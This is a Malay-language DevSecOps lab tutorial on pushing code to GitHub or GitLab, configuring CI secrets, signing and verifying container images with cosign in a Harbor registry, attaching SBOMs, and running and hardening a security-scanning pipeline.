`exit=0` bermakna pintu SCA akan lulus. Jika `exit=1`, jalankan tanpa `> /dev/null` dan lihat CVE yang masih tinggal: kemas kini pakej itu seperti dalam Modul 3.

</div>

### 6.1 Langkah 5: commit dan hantar ke platform CI

**Semak dahulu apa yang akan masuk git:**

```bash
git add -A
git status --short
```

Senarai mesti mengandungi `.gitignore`, `gitleaks-baseline.json`, `.trivyignore` (Trek A) dan perubahan kod Modul 1 hingga 5. Ia **tidak boleh** mengandungi `cosign.key`, `.env`, `zap-hasil/` atau `sbom.cdx.json`. Jika ada, keluarkan dengan `git restore --staged <fail>` dan semak semula Langkah 2.

<div class="ci ci-gh" markdown="1">

**Commit dan tolak ke GitHub.** Cipta repo baharu di GitHub (UI: **New repository**, nama `devsecops-lab`, jangan tambah README). Kemudian, dari `~/devsecops-lab`:

```bash
git commit -m "Pembaikan keselamatan Modul 1 hingga 5"
git remote rename origin github 2>/dev/null   # origin lama menunjuk ke repo instruktur (baca sahaja)
git remote add origin https://github.com/NAMA_ANDA/devsecops-lab.git
git push -u origin main
```

**Sahkan.** `git remote -v` menunjukkan `origin` ke repo GitHub **anda** dan `github` ke repo instruktur. Muat semula halaman repo di GitHub: fail `keselamatan.yml`, `.gitignore` dan `gitleaks-baseline.json` mesti kelihatan di akar.

> **Jika GitHub menyekat push** kerana mengesan secret (push protection), baca mesej itu: ia menunjuk fail dan baris. Semua secret dalam repo ini palsu dan direka supaya tidak menyerupai format token sebenar, jadi ini sepatutnya tidak berlaku; jika ia berlaku, jangan bypass tanpa membaca apa yang ditemui.

</div>

<div class="ci ci-gl" markdown="1">

**Commit dan tolak ke GitLab.** Projek `<pengguna>/devsecops-lab` di GitLab anda (`<url-gitlab-anda>`) sudah wujud dan sudah menerima push pertama (Langkah 0). Dari `~/devsecops-lab`:

```bash
git commit -m "Pembaikan keselamatan Modul 1 hingga 5"
git remote -v
git push origin main
```

`git remote -v` mesti menunjukkan `origin` ke GitLab anda dan `github` ke GitHub instruktur (Langkah 0c). Jika `origin` masih GitHub instruktur, ulang Langkah 0c dan 0e: menolak ke GitHub instruktur memberi `Invalid username or token`. Git meminta nama pengguna dan kata laluan GitLab anda. Jika `git` memberi ralat sijil (`SSL certificate problem`), CA GitLab anda belum dipercayai dalam terminal Ubuntu: lihat jadual masalah Langkah 0.

**Sahkan.** Buka projek anda di GitLab dan muat semula: fail `gitlab-ci.yml`, `.gitignore` dan `gitleaks-baseline.json` mesti kelihatan di akar. (Pipeline ringkas Makmal 2.8 mungkin berjalan sekali lagi: biarkan.)

</div>

### 6.1 Langkah 6: pembolehubah dan secret

<div class="ci ci-gh" markdown="1">

**Di mana.** Di GitHub, dalam repo anda: **Settings → Secrets and variables → Actions**. Tab **Variables** untuk nilai biasa, tab **Secrets** untuk nilai rahsia. Klik **New repository variable** atau **New repository secret** bagi setiap baris:

| Tab | Nama | Nilai | Dari mana |
|---|---|---|---|
| Variables | `APP_DIR` | `aspnet-app` (Trek A) atau `laravel-app` (Trek B) | trek anda |
| Variables | `HARBOR_USER` | `robot$pesertaNN+ci` | [Makmal 4.6](../modul-4-container-iac/README.md#makmal-4-6-robot-account-untuk-ci) |
| Variables | `HARBOR_PROJECT` | `pesertaNN` | nombor peserta anda |
| Secrets | `HARBOR_PASSWORD` | rahsia robot | Makmal 4.6 (pengurus kata laluan anda) |
| Secrets | `HARBOR_CA` | seluruh kandungan `ca.crt`, termasuk baris `BEGIN` dan `END` | `cat ~/um-devsecops/devsecops-tutorial/00-persediaan/ca.crt` |
| Secrets | `COSIGN_PRIVATE_KEY` | kandungan `cosign.key` | tambah dalam **Makmal 6.2 Langkah 6** |
| Secrets | `COSIGN_PASSWORD` | kata laluan kunci cosign | tambah dalam **Makmal 6.2 Langkah 6** |

**Kenapa.** Pipeline membaca nilai ini melalui `${{ vars.NAMA }}` dan `${{ secrets.NAMA }}`. Secret tidak pernah ditulis dalam fail pipeline, dan GitHub menyembunyikannya (`***`) dalam log.

**Sahkan.** Tab **Variables** menyenaraikan 3 nama dan tab **Secrets** menyenaraikan 2 nama (`HARBOR_PASSWORD`, `HARBOR_CA`). Nilai secret tidak boleh dilihat semula selepas disimpan: itu normal. Nama mesti dieja **tepat** (huruf besar).

</div>

<div class="ci ci-gl" markdown="1">

**Di mana.** Di GitLab, dalam projek anda: **Settings → CI/CD → Variables → Add variable**. Tambah satu demi satu; pilih **Type**, tandakan bendera seperti dalam jadual, isi **Key** dan **Value**:

| Key | Value | Type dan bendera | Dari mana |
|---|---|---|---|
| `APP_DIR` | `aspnet-app` atau `laravel-app` | Variable | trek anda |
| `HARBOR_USER` | `robot$pesertaNN+ci` | Variable; **nyahpilih "Expand variable reference"** (lihat amaran di bawah) | [Makmal 4.6](../modul-4-container-iac/README.md#makmal-4-6-robot-account-untuk-ci) |
| `HARBOR_PROJECT` | `pesertaNN` | Variable | nombor peserta anda |
| `HARBOR_PASSWORD` | rahsia robot | Variable; **Masked**, **Protected** | Makmal 4.6 (pengurus kata laluan anda) |
| `HARBOR_CA` | seluruh kandungan `ca.crt`, termasuk baris `BEGIN` dan `END` | **File** | `cat ~/um-devsecops/devsecops-tutorial/00-persediaan/ca.crt` |
| `COSIGN_PRIVATE_KEY` | kandungan `cosign.key` | **File**; **Protected** | tambah dalam **Makmal 6.2 Langkah 6** |
| `COSIGN_PASSWORD` | kata laluan kunci cosign | Variable; **Masked**, **Protected** | tambah dalam **Makmal 6.2 Langkah 6** |

> **Amaran: GitLab mengembangkan `$` dalam nilai pembolehubah.** `robot$pesertaNN+ci` dibaca sebagai `robot` + pembolehubah `pesertaNN` (kosong) + `+ci`, jadi `docker login` gagal dengan `unauthorized`. Nyahpilih **Expand variable reference** pada `HARBOR_USER` (dalam API, `raw=true`).
>
> **Protected** bermakna pembolehubah hanya diberi kepada pipeline pada cawangan atau tag yang dilindungi. Pastikan `main` ialah cawangan dilindungi (Settings → Repository → Protected branches); pipeline pada cawangan lain, termasuk merge request daripada cawangan biasa, tidak akan menerima secret ini. Itulah yang kita mahu.

**Kenapa jenis File.** Untuk pembolehubah jenis **File**, GitLab menulis nilai ke fail sementara dan memberi job **laluan** fail itu. Pipeline menggunakannya terus sebagai laluan: `SSL_CERT_FILE: $HARBOR_CA` dan `cosign sign --key "$COSIGN_PRIVATE_KEY"`.

**Sahkan.** Senarai Variables menunjukkan 5 baris setakat ini. Lajur **Type** menunjukkan `File` untuk `HARBOR_CA`; `HARBOR_PASSWORD` bertanda Masked dan Protected.

**Runner.** Pipeline ini memerlukan runner jenis Docker yang didaftarkan pada **GitLab anda** (runner projek atau instance), yang memasang soket Docker (`/var/run/docker.sock`) supaya job `imej` boleh membina imej. Semak di **Settings → CI/CD → Runners**: mesti ada sekurang-kurangnya satu runner berstatus hijau (*online*); jika tiada, pasang GitLab Runner pada server anda dan daftarkannya dengan executor `docker` (<https://docs.gitlab.com/runner/install/>). Hos runner mesti boleh mencapai `harbor.lab.test`: tambah baris `harbor.lab.test` dalam `/etc/hosts` server itu seperti Persediaan 4a, dan kerana job menolak melalui Docker hos, letak CA lab di `/etc/docker/certs.d/harbor.lab.test/ca.crt` pada server itu. Soket Docker memberi job kuasa penuh ke atas Docker hos, jadi susunan ini wajar untuk makmal sahaja; Makmal 6.4 membincangkannya.

</div>

---

## Makmal 6.2: cosign: tandatangan dan sahkan secara setempat

**Tujuan.** Faham tandatangan sebelum mengautomasikannya.

**Di mana.** Semua arahan dalam Makmal 6.2 dijalankan **dengan tangan di laptop** (terminal Ubuntu, dari `~/devsecops-lab`). Pipeline belum menjalankan cosign; itu berlaku dalam Makmal 6.3.

### 6.2 Langkah 1: pasang cosign

Pasang cosign (versi dikunci, disahkan dengan checksum). Binari dimuat turun ke folder semasa, dipasang ke `/usr/local/bin`, kemudian salinan dalam repo dibuang:

```bash
curl -fsSL -o cosign https://github.com/sigstore/cosign/releases/download/v3.1.4/cosign-linux-amd64
echo "424e2c97d0b45fd7a6b608a87f090f35633f4c23ece5f092d48bba11aaf4bbfa  cosign" | sha256sum -c -
sudo install -m 0755 cosign /usr/local/bin/cosign && rm cosign
cosign version | grep GitVersion
```

**Sahkan.** Baris terakhir mesti `GitVersion:    v3.1.4`.

> Jika muat turun daripada GitHub gagal (kami pernah melihat ralat 504 pada fail release), ambil binari yang sama daripada imej cosign, yang dikunci pada digest. Ini juga cara pipeline GitLab dalam Makmal 6.3 mendapatkan cosign:
>
> ```bash
> C=$(docker create ghcr.io/sigstore/cosign/cosign@sha256:0f06154836d2de34f887a5c273506d52ca43edaa1d9e53e6510fa78a48f69c2d)
> docker cp "$C:/ko-app/cosign" ./cosign && docker rm "$C"
> sudo install -m 0755 cosign /usr/local/bin/cosign && rm cosign
> ```
>
> Binari ini bukan salinan bait-ke-bait fail release (checksumnya berbeza) tetapi versi yang sama, `v3.1.4`.

### 6.2 Langkah 2: jana pasangan kunci

Dari akar repo `~/devsecops-lab`, jana pasangan kunci (kata laluan kunci disimpan dalam pemboleh ubah untuk sesi ini; guna kata laluan anda sendiri):

```bash
export COSIGN_PASSWORD='kata-laluan-kunci-anda'
cosign generate-key-pair
ls cosign.key cosign.pub
```

**Sahkan.** Dua fail wujud, dan `git check-ignore cosign.key` mencetak `cosign.key` (diabaikan oleh git, Makmal 6.1 Langkah 2). Ingat kata laluan ini: anda memerlukannya lagi dalam Langkah 6. Jika terminal ditutup, tetapkan semula dengan `export COSIGN_PASSWORD=...` sebelum arahan `cosign sign` atau `cosign attest`.

> Jika anda akan menggunakan GitLab dan menandakan `COSIGN_PASSWORD` sebagai **Masked**, kata laluan mesti sekurang-kurangnya 8 aksara tanpa aksara khas yang GitLab tidak benarkan dalam nilai bertopeng (huruf dan nombor sahaja ialah paling selamat).

### 6.2 Langkah 3: tandatangani dan sahkan imej

**Imej mana?** Imej `:selamat` yang anda bina di laptop dalam [Makmal 4.3](../modul-4-container-iac/README.md#makmal-4-3-binaan-yang-lebih-selamat) dan **tolak ke Harbor** dalam [Makmal 4.4](../modul-4-container-iac/README.md#makmal-4-4-harbor). Arahan `cosign` berjalan di laptop, tetapi ia menandatangani imej **yang berada di Harbor**. cosign membaca digest imej daripada registry dan menyimpan tandatangan sebagai artifak di repositori Harbor yang sama. Imej yang hanya ada di laptop (`docker images`) tidak boleh ditandatangani dengan cara ini.

Tetapkan nama imej (`P` = projek Harbor anda), kemudian semak bahawa imej itu memang ada di Harbor:


<div class="trk trk-a" markdown="1">

```bash
P=peserta03   # nombor anda
IMG=harbor.lab.test/$P/aspnet-app:selamat
```

</div>

<div class="trk trk-b" markdown="1">

```bash
P=peserta03   # nombor anda
IMG=harbor.lab.test/$P/laravel-app:selamat
```

</div>

```bash
docker buildx imagetools inspect $IMG | head -3
```

**Sahkan.** Baris pertama ialah `Name: harbor.lab.test/...:selamat`, diikuti `MediaType` dan `Digest: sha256:...`. Jika anda mendapat `not found` atau `unauthorized`, imej belum ada di Harbor (atau anda belum log masuk). Bina dan tolak dahulu dari laptop, seperti Makmal 4.3 dan 4.4:

```bash
APP=${IMG#*/*/}; APP=${APP%:*}          # aspnet-app atau laravel-app
docker login harbor.lab.test -u $P
docker buildx build --provenance=false --sbom=false --load -t $IMG $APP
docker push $IMG
sleep 20                                 # tunggu imbasan Harbor selesai
docker buildx imagetools inspect $IMG | head -3
```

Kemudian tandatangani. Ini tandatangan **pertama** imej ini: Modul 4 hanya membina dan menolaknya ke Harbor, tanpa cosign. Tandatangan dibuat pada **digest** (kandungan tepat), bukan tag:

```bash
D=$(docker buildx imagetools inspect --format '{{.Manifest.Digest}}' $IMG)
REF=${IMG%:*}@$D
echo $REF
cosign sign --key cosign.key --yes --new-bundle-format=false --use-signing-config=false $REF
cosign verify --key cosign.pub $REF | head -c 300; echo
```

> **Tunggu imbasan Harbor selesai sebelum mengakses imej.** Dengan polisi pencegahan dihidupkan, Harbor menyekat capaian ke imej yang belum diimbas (HTTP 412) sehingga imbasan selesai. Jika `imagetools inspect` atau `cosign sign` gagal dengan 412, tunggu beberapa saat dan ulang. Pipeline dalam Makmal 6.3 menunggu secara automatik.

> Bendera `--new-bundle-format=false --use-signing-config=false` memilih format tandatangan lama (tag `.sig`) yang boleh disahkan oleh Kyverno 1.19 dalam Modul 7.

### 6.2 Langkah 4: uji imej tanpa tandatangan

Kini uji **imej tanpa tandatangan**. Tandatangan melekat pada **digest**, jadi cipta imej yang **berbeza** (tambah satu label), tolak, dan cuba sahkan:

<div class="trk trk-a" markdown="1">

```bash
APP=aspnet-app
```

</div>

<div class="trk trk-b" markdown="1">

```bash
APP=laravel-app
```

</div>

```bash
printf 'FROM %s\nLABEL ujian=belum-sah\n' "$IMG" | docker buildx build --provenance=false --sbom=false --load -t harbor.lab.test/$P/$APP:belum-sah -
docker push harbor.lab.test/$P/$APP:belum-sah
sleep 20   # tunggu imbasan Harbor selesai
D2=$(docker buildx imagetools inspect --format '{{.Manifest.Digest}}' harbor.lab.test/$P/$APP:belum-sah)
cosign verify --key cosign.pub harbor.lab.test/$P/$APP@$D2; echo "exit=$?"
```

### 6.2 Langkah 5: lampirkan SBOM

Lampirkan **SBOM** sebagai attestation dan sahkannya:

```bash
trivy image --quiet --format cyclonedx --output sbom.cdx.json $IMG
cosign attest --key cosign.key --type cyclonedx --predicate sbom.cdx.json --yes $REF
cosign verify-attestation --key cosign.pub --type cyclonedx $REF > /dev/null && echo "attestation sah"
cosign tree $REF
```

`cosign tree` menunjukkan bukti yang melekat pada imej: tandatangan dan SBOM.

<details>
<summary>Jawapan: apa yang berlaku?</summary>

`cosign sign` menolak satu artifak tandatangan ke Harbor (dalam repositori yang sama), `cosign verify` mengesahkannya dengan kunci awam dan memulangkan `exit 0`. Untuk imej dengan digest berbeza yang tidak ditandatangani, `cosign verify` memulangkan `no signatures found` dan exit tidak sifar: ini yang akan digunakan oleh pintu admission dalam Modul 7. `cosign tree` memaparkan dua artifak yang melekat: tandatangan dan SBOM CycloneDX.
</details>

### 6.2 Langkah 6: simpan kunci cosign di platform CI

**Apa.** Dua nilai yang pipeline perlukan untuk menandatangani imej: kunci peribadi `cosign.key` dan kata laluannya. Paparkan kunci (salin **semua** baris, termasuk baris `-----BEGIN ...` dan `-----END ...`):

```bash
cat cosign.key
```

<div class="ci ci-gh" markdown="1">

Di GitHub: **Settings → Secrets and variables → Actions → Secrets → New repository secret**:

| Nama | Nilai |
|---|---|
| `COSIGN_PRIVATE_KEY` | output `cat cosign.key` |
| `COSIGN_PASSWORD` | kata laluan yang anda tetapkan dalam `COSIGN_PASSWORD` (Langkah 2) |

**Sahkan.** Tab **Secrets** kini menyenaraikan 4 nama: `HARBOR_PASSWORD`, `HARBOR_CA`, `COSIGN_PRIVATE_KEY`, `COSIGN_PASSWORD`.

</div>

<div class="ci ci-gl" markdown="1">

Di GitLab: **Settings → CI/CD → Variables → Add variable**:

| Key | Value | Type dan bendera |
|---|---|---|
| `COSIGN_PRIVATE_KEY` | output `cat cosign.key` | **File**; **Protected** |
| `COSIGN_PASSWORD` | kata laluan yang anda tetapkan dalam `COSIGN_PASSWORD` (Langkah 2) | Variable; **Masked**, **Protected** |

**Sahkan.** Senarai Variables kini 7 baris. `COSIGN_PRIVATE_KEY` jenis `File`.

</div>

**Kenapa.** Kunci yang sama menandatangani secara setempat (makmal ini) dan dalam pipeline, jadi `cosign.pub` yang sama mengesahkan kedua-duanya, termasuk dalam pintu admission Modul 7. `cosign.key` kekal pada laptop anda dan dalam secret platform sahaja, **tidak** dalam git (Makmal 6.1 Langkah 2).


### 6.2 Langkah 7 (pilihan): latih cosign dengan app Express ringkas

**Apa.** Satu app Node.js Express yang sangat kecil (`express-cosign/` dalam repo lab: `GET /` dan `GET /health` pada port 3000, pengguna bukan root, `HEALTHCHECK`). Gunakannya untuk mengulang Langkah 3 dan 4 pada imej yang anda bina sendiri dari awal, tanpa menyentuh imej `:selamat` app lab.

**Kenapa.** Imej ini kecil dan cepat dibina, jadi anda boleh mengulang kitaran bina, tolak, tandatangan dan sahkan beberapa kali dan melihat bahawa tandatangan melekat pada **digest**: setiap binaan yang berbeza perlu ditandatangani semula.

Folder `express-cosign/` berada di akar repo lab instruktur. Tarik ke repo lab anda (sama seperti 6.1 Langkah 1), dari akar repo, tempat `cosign.key` dan `cosign.pub` dijana dalam Langkah 2:

```bash
cd ~/devsecops-lab                      # atau ~/modul-cicd jika anda bermula dengan folder baharu
git pull --no-rebase --no-edit github main
ls -A express-cosign
```

**Sahkan.** `ls -A` menunjukkan `Dockerfile`, `server.js`, `healthcheck.js`, `package.json`, `package-lock.json`, `.dockerignore` dan `.gitignore`. Jika `git pull` berhenti dengan `untracked working tree files would be overwritten by merge`, anda pernah menyalin folder ini sendiri: alihkan dahulu (`mv express-cosign ~/express-cosign-lama`), kemudian ulang `git pull`. Jangan klon semula repo lab.

Bina dan uji secara setempat:

```bash
P=peserta03   # nombor anda
IMG=harbor.lab.test/$P/express-cosign:1.0
docker buildx build --provenance=false --sbom=false --load -t $IMG express-cosign
docker run -d --name express-cosign -p 3000:3000 $IMG
sleep 5
curl -s localhost:3000/; echo
curl -s localhost:3000/health; echo
docker exec express-cosign id
docker rm -f express-cosign
```

**Sahkan.** `curl` pertama memulangkan `{"mesej":"Hello dari express-cosign","versi":"1.0.0"}`, yang kedua `{"status":"ok"}`, dan `id` mencetak `uid=1000(node)` (bukan root). Jika port 3000 sudah digunakan, guna `-p 3001:3000` dan `curl localhost:3001`.

Tolak, tandatangan dan sahkan (sama seperti Langkah 3):

```bash
docker login harbor.lab.test -u $P
docker push $IMG
sleep 20                                 # tunggu imbasan Harbor selesai
D=$(docker buildx imagetools inspect --format '{{.Manifest.Digest}}' $IMG)
REF=${IMG%:*}@$D
echo $REF
cosign sign --key cosign.key --yes --new-bundle-format=false --use-signing-config=false "$REF"
cosign verify --key cosign.pub "$REF" | head -c 300; echo
cosign tree "$REF"
```

**Sahkan.** `cosign verify` mencetak JSON yang mengandungi `"docker-manifest-digest":"sha256:..."` sama dengan `$D`, dan `cosign tree` menunjukkan satu tag `sha256-....sig`. Di Harbor, repositori `express-cosign` kini ada imej bertanda tandatangan. Untuk melihat kegagalan, ulang Langkah 4 dengan `APP=express-cosign`: imej berlabel `belum-sah` memberi `no signatures found`.

> Jika folder `express-cosign/` tiada selepas `git pull`, semak `git remote -v` (remote `github` mesti menunjuk ke `ryzam/um-devsecops-lab`, 6.1 Langkah 0); jika masih tiada, beritahu instruktur. Folder ini menjadi sebahagian repo lab anda; `cosign.key` tetap diabaikan oleh `.gitignore`.

---

## Makmal 6.3: Jalankan pipeline

**Tujuan.** Mengautomasikan semua yang anda lakukan secara manual.

**Di mana.** Mulai makmal ini, imbasan, binaan imej, tolakan ke Harbor dan cosign berjalan **dalam pipeline** (runner GitLab atau GitHub Actions), bukan di laptop. Pipeline penuh bermula sebaik anda menolak fail pipeline dalam Langkah 2. Arahan setempat yang tinggal dalam 6.3 (contohnya `semgrep` dalam Langkah 3) hanya untuk menyemak pembaikan sebelum menolak semula.

<div class="ci ci-gh" markdown="1">

**Langkah 1: letak fail pipeline di tempat yang GitHub baca.** GitHub hanya menjalankan workflow dalam folder `.github/workflows/`. Salinan `keselamatan.yml` di akar repo (Makmal 6.1 Langkah 1) hanyalah rujukan; ia tidak dijalankan.

```bash
mkdir -p .github/workflows
cp keselamatan.yml .github/workflows/keselamatan.yml
```

**Sahkan.**

```bash
ls .github/workflows/
diff keselamatan.yml .github/workflows/keselamatan.yml && echo "sama"
```

Output: `keselamatan.yml`, kemudian `sama`. Fail ini tidak perlu diubah: trek anda dipilih oleh pembolehubah `APP_DIR` (Makmal 6.1 Langkah 6), bukan dalam fail.

**Langkah 2: commit dan tolak.**

```bash
git add .github/workflows/keselamatan.yml
git commit -m "Tambah pipeline keselamatan"
git push
```

**Sahkan.** Buka tab **Actions** di GitHub: larian bernama `keselamatan` muncul dalam beberapa saat. Jika tiada, semak bahawa fail berada tepat di `.github/workflows/` (bukan `.github/workflow/`) dan tab Actions tidak dimatikan dalam **Settings → Actions**.

Ikuti larian itu, dan baca fail sambil menunggu. Dua job:

- **`imbas`**: Gitleaks (sejarah, dengan baseline), Semgrep (`--severity ERROR --error`), Trivy fs (SCA) dan Trivy config (Dockerfile, `k8s/`, `terraform/`), semuanya sebagai pintu. Berjalan pada **push dan PR**.
- **`imej`**: bina, imbas imej (gagal jika ada Critical), jana SBOM, tolak ke Harbor, **tunggu imbasan Harbor**, pasang cosign, tandatangani dan lampirkan SBOM. Berjalan pada **push sahaja** kerana ia memerlukan secret.

Soalan:

1. Kenapa job `imej` tidak berjalan pada pull request?
2. Kenapa tiada action pihak ketiga selain `actions/checkout`?
3. Apa gunanya langkah "Tunggu imbasan Harbor selesai"?

<details>
<summary>Jawapan</summary>

1. Pull request (terutama daripada fork) tidak patut mendapat secret. Job yang memegang secret dan menolak imej hanya berjalan selepas kod digabung ke `main`.
2. Setiap action pihak ketiga ialah kod luar yang berjalan dalam pipeline anda. Menggunakan imej Docker dengan versi dikunci (yang sama seperti `alat.sh`) mengurangkan permukaan itu dan memberi hasil yang sama seperti yang anda uji secara setempat. `actions/checkout` pula disematkan pada **SHA commit** bukan tag.
3. Dengan polisi pencegahan Harbor, imej yang belum selesai diimbas disekat (412). Tanpa menunggu, `cosign sign` yang mengakses imej itu boleh gagal secara rawak.
</details>

</div>

<div class="ci ci-gl" markdown="1">

**Langkah 1: ganti fail pipeline Makmal 2.8.** GitLab hanya membaca `.gitlab-ci.yml` (bermula dengan titik) di akar repo. Salinan `gitlab-ci.yml` (tanpa titik, Makmal 6.1 Langkah 1) hanyalah rujukan. Salin ke atas fail ringkas dengan satu job `sast` yang anda cipta dalam Makmal 2.8:

```bash
cp gitlab-ci.yml .gitlab-ci.yml
```

Fail baharu mengandungi job `sast` yang sama, ditambah tiga job imbasan lain dan job `imej`. Pengecualian `--exclude Dockerfile` dibuang kerana Dockerfile sudah dibaiki dalam Modul 4. Nilai `APP_DIR: aspnet-app` dalam fail ialah lalai sahaja: pembolehubah projek `APP_DIR` (Makmal 6.1 Langkah 6) mengatasinya, jadi Trek B tidak perlu mengubah fail.

**Sahkan.**

```bash
head -2 .gitlab-ci.yml
grep -c "exclude Dockerfile" .gitlab-ci.yml
```

Baris pertama mesti `# Pipeline keselamatan untuk Kedai Bengkel (GitLab CI/CD).`, dan `grep -c` mesti mencetak `0`.

**Langkah 2: commit dan tolak.**

```bash
git add .gitlab-ci.yml
git commit -m "Tambah pipeline keselamatan"
git push origin main
```

**Sahkan.** Buka **Build → Pipelines** di GitLab: pipeline baharu mempunyai **dua** peringkat, `imbas` (empat job) dan `imej`. Jika hanya ada satu job `sast`, fail lama Makmal 2.8 masih digunakan: ulang Langkah 1. Jika pipeline memaparkan ralat sintaks YAML, buka **Build → Pipeline editor** untuk melihat baris yang rosak.

Ikuti larian itu, dan baca fail sambil menunggu. Dua peringkat:

- **`imbas`**: empat job **selari**, setiap satu dalam imej alat dengan versi dikunci: `secret-detection` (Gitleaks, sejarah, dengan baseline), `sast` (Semgrep, `--severity ERROR --error`), `sca` (Trivy fs) dan `iac` (Trivy config untuk Dockerfile, `k8s/`, `terraform/`). Semuanya pintu. Berjalan pada **merge request dan pada `main`**.
- **`imej`**: bina, imbas imej (gagal jika ada Critical), jana SBOM, tolak ke Harbor, **tunggu imbasan Harbor**, ambil cosign, tandatangani dan lampirkan SBOM. Berjalan pada **`main` sahaja**, selepas semua job `imbas` lulus.

Soalan:

1. Kenapa job `imej` tidak berjalan pada merge request?
2. Kenapa kita tidak menggunakan templat siap pakai GitLab (`include: template: Security/SAST.gitlab-ci.yml`)?
3. Dalam job `imej`, kenapa SBOM ditulis dengan `> sbom.cdx.json` dan bukan `--output` dengan `-v "$PWD":/work`?

<details>
<summary>Jawapan</summary>

1. Merge request tidak patut mendapat secret. Pembolehubah `HARBOR_PASSWORD` dan kunci cosign ditandakan **Protected**, jadi hanya pipeline pada cawangan dilindungi (`main`) menerimanya; `rules:` pada job `imej` juga menghadkannya kepada cawangan lalai.
2. Templat bawaan menjalankan alat yang dipilih GitLab, dengan versi yang dipilihnya, dan paparan laporan keselamatan penuh (papan pemuka, widget MR) bergantung pada peringkat langganan. Dengan job biasa, hasil sama seperti yang anda uji secara setempat, kod keluar menjadi pintu, dan ia berfungsi pada semua peringkat.
3. Job menggunakan soket Docker hos. Apabila job menjalankan `docker run -v "$PWD":/work`, Docker hos memasang folder `$PWD` pada **hos**, bukan folder dalam kontena job, jadi fail output tidak pernah muncul dalam job. Output ke stdout ditangkap oleh job itu sendiri.
</details>

</div>

### 6.3 Langkah 3: jika pintu gagal pada kod anda

Ini normal dan sebahagian daripada pelajaran. Klik job yang merah, baca log dan baiki. Dua sebab biasa:

<div class="trk trk-a" markdown="1">

**Semgrep** menanda dua temuan ERROR yang tinggal selepas pembaikan: `SCS0001` pada `Process.Start` (kod sudah selamat, tetapi peraturan menanda penggunaannya) dan `SCS0002` pada `SqliteCommand` dalam fungsi `Exec` (SQL benih tetap). Terima kedua-duanya **dengan alasan** seperti dalam Modul 2.7, dengan komen `nosemgrep` pada baris **sebelum** kod yang ditanda dalam `aspnet-app/Program.cs`.

**Apa.** Dua arahan `sed` di bawah menyisipkan komen itu di tempat yang betul (anda juga boleh menaipnya sendiri dengan `nano aspnet-app/Program.cs`):

```bash
sed -i '/using var p = Process.Start(psi)!;/i\    // nosemgrep: gitlab.security_code_scan.SCS0001-1 -- hos disahkan dengan regex, hujah dihantar sebagai senarai' aspnet-app/Program.cs
sed -i '/static void Exec(SqliteConnection conn, string sql)/,/ExecuteNonQuery/{/new SqliteCommand(sql, conn);/i\        // nosemgrep: gitlab.security_code_scan.SCS0002-1 -- SQL benih data tetap, tiada input pengguna
}' aspnet-app/Program.cs
```

Jalankan **sekali** sahaja. Arahan kedua hanya menyentuh `SqliteCommand` dalam fungsi `Exec`; `SqliteCommand` dalam `/search` dan `/login` menggunakan parameter dan tidak perlu komen.

**Sahkan.**

```bash
grep -n -A1 nosemgrep aspnet-app/Program.cs
semgrep scan --quiet --config p/default --config p/gitlab --config p/phpcs-security-audit --severity ERROR --error aspnet-app; echo "exit=$?"
```

`grep` mesti menunjukkan tepat **dua** komen, setiap satu diikuti baris `Process.Start` dan `new SqliteCommand(sql, conn)`. Jika ada komen berganda, buang pendua dengan `nano`. Arahan `semgrep` ialah arahan yang sama seperti job `sast`: `exit=0` bermakna job itu akan lulus.

</div>

<div class="trk trk-b" markdown="1">

**Semgrep** menanda MD5 (`weak-crypto`, tiga lokasi) dan `exec-use` (`shell_exec`).

**Apa (1): tampalan bcrypt.** MD5 untuk kata laluan ialah vulnerability **sebenar**: jangan tutup dengan `nosemgrep`. Tampalan `laravel-hash.patch` (ditarik dalam Makmal 6.1 Langkah 1) menggantikan MD5 dengan `password_hash`/`password_verify` dalam seeder dan log masuk:

```bash
git apply --check laravel-hash.patch && git apply laravel-hash.patch
git diff --stat
```

Tampalan ini mengandaikan pembaikan SAST Modul 2 (`laravel-web-baiki.php`) dan tampalan DAST Modul 5 (`laravel-dast.patch`) sudah ada; kami menguji urutan itu. Jika `git apply --check` gagal, semak `git diff --stat` dan pastikan kedua-duanya sudah diterapkan.

**Apa (2): terima `exec-use` dengan alasan.** Kod sudah selamat (`escapeshellarg` dan regex), jadi tambah komen `nosemgrep` pada baris sebelum `shell_exec` dalam `laravel-app/routes/web.php` (atau taip sendiri dengan `nano`):

```bash
sed -i "/shell_exec('ping -c 1 '/i\    // nosemgrep: php.lang.security.exec-use.exec-use -- hos disahkan dengan regex dan escapeshellarg" laravel-app/routes/web.php
```

Jalankan **sekali** sahaja.

**Sahkan.**

```bash
grep -rn md5 laravel-app/routes laravel-app/database
grep -n -A1 nosemgrep laravel-app/routes/web.php
semgrep scan --quiet --config p/default --config p/gitlab --config p/phpcs-security-audit --severity ERROR --error laravel-app; echo "exit=$?"
```

`grep md5` tidak patut mencetak apa-apa. `grep nosemgrep` mesti menunjukkan **satu** komen diikuti baris `shell_exec`. Arahan `semgrep` ialah arahan yang sama seperti job `sast`: `exit=0` bermakna job itu akan lulus.

</div>

**Tolak pembaikan.** Selepas `exit=0`:

```bash
git add -A
git status --short
git commit -m "Baiki temuan Semgrep untuk pipeline"
git push
```

`git status --short` hanya patut menunjukkan fail dalam folder app anda. Jika `git push` memberi ralat, semak `git remote -v` (`origin` mesti repo anda), kemudian guna `git push origin main`.

**Trivy** boleh gagal kerana pengecualian (`.trivyignore`) belum dalam repo (Makmal 6.1 Langkah 4), atau manifest `k8s/` masih asal: pembaikannya ada dalam Modul 7. Pipeline akan lulus sepenuhnya selepas Modul 7.

> **Harbor dan Trivy CLI boleh berbeza pendapat.** Pintu `imej` kita gagal pada **Critical** (Trivy CLI), manakala polisi Harbor menyekat capaian pada **High** (pengimbas Trivy dalam Harbor, versi dan pangkalan data vulnerabilitynya sendiri). Imej yang bersih mengikut CLI boleh disekat oleh Harbor dengan HTTP 412 pada langkah tandatangan. Itu bukan pepijat pipeline: dua alat, dua pangkalan data. Baiki vulnerability yang Harbor tunjuk, atau (untuk vulnerability tanpa pembaikan) gunakan allowlist projek dengan tarikh tamat.

---

## Makmal 6.4: Kerasnya pipeline

**Tujuan.** Membaca dan memperbaiki pipeline dari sudut keselamatan.

<div class="ci ci-gh" markdown="1">

**Audit.** Dalam `keselamatan.yml`, cari bukti bagi setiap kawalan ini dan tulis nombor barisnya:

1. `GITHUB_TOKEN` berkebenaran minimum.
2. Action disematkan pada SHA.
3. `persist-credentials: false` pada checkout.
4. Secret dihantar melalui `env:`, bukan diselit dalam `run:`.
5. `timeout-minutes` pada setiap job.
6. cosign dimuat turun dengan **checksum**.

